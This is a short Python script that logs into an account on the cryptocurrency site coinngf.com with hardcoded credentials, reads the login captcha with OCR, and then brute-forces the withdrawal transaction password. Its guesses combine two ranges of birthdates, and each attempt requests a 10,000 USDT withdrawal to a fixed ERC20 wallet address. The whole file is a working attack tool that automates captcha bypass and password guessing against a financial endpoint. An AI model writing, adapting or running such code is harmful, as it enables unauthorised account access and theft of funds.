# -*- coding: utf-8 -*-
"""
Created on Fri Aug  8 20:06:54 2025

@author: tim
"""

#import pyautogui
import time
import requests
import json
from datetime import date,datetime, timedelta
import easyocr
import re
from PIL import Image
import io, os
fa_start_date = date(1980, 1, 1)
fa_end_date = date(2007, 1, 1)
son_start_date = date(2000, 1, 1)
son_end_date = date(2025, 4, 30)


def login():
    session = requests.Session()
    # Step 2: Get captcha image
    captcha_response = session.get('https://coinngf.com/index/passport/captcha.html')

    # Save and read captcha image
    if not os.path.exists('images'):
        os.makedirs('images')
    with open('images/test.jpeg','wb') as imgfile:
        imgfile.write(captcha_response.content)

    # Step 3: Solve captcha
    reader = easyocr.Reader(['en'], gpu=True)
    verifystring = reader.readtext('images/test.jpeg', detail=0, paragraph=False)
    verifystring = ''.join(verifystring)
    verifycode = re.findall(r'\d+', verifystring)
    verifycode = ''.join(verifycode)

    # Step 4: Prepare login data
    login_headers = {"content-type":"application/x-www-form-urlencoded; charset=UTF-8"}
    login_payload = {"phone_mob":"TT0816","pwd":"FC0211","captcha":verifycode}

    # Step 5: Send login request
    login_response = session.post("https://coinngf.com/index/passport/login.html", data=login_payload, headers=login_headers)
    login_result = json.loads(login_response.text)
    print(login_result["msg"])
    if login_result["msg"] != "Login Successful":
        print("Login failed, retrying...")
        session = login()  # Retry login if failed
        
    return session

gkey = 291415
a = (fa_end_date-fa_start_date).days
b = (son_end_date-son_start_date).days
print(a, b)
while gkey < 91233362:
    websession = login()
    for i in range((fa_end_date-fa_start_date).days):
        FBD = (fa_start_date+timedelta(days=i)).strftime("%y%m%d")
        #print(FBD)
        for j in range((son_end_date-son_start_date).days):
            SBD = (son_start_date+timedelta(days=j)).strftime("%y%m%d")
            key = f"{FBD}{SBD}"
            if i*9251 + j <gkey:
                print(f"{key} \r", end="")
                continue
            payload = {
                "money": "10000",
                "wallet_type": "erc20",
                "usdt_wallet": "0x70a3bdbc51c6bb494db23d69662a809fe6f0cb86",
                "paypwd":f"{key}"
            }
            #gkey = i*9251 + j
            response = websession.post("https://coinngf.com/index/withdraw/withdraw.html", data=payload)
            result = json.loads(response.text)
            
            if result["msg"] == "Incorrect Transaction Password":
                print(f"{key} fail {i*9251 + j} {datetime.now()}")
            else:
                print(f"{key} password found")
                break


                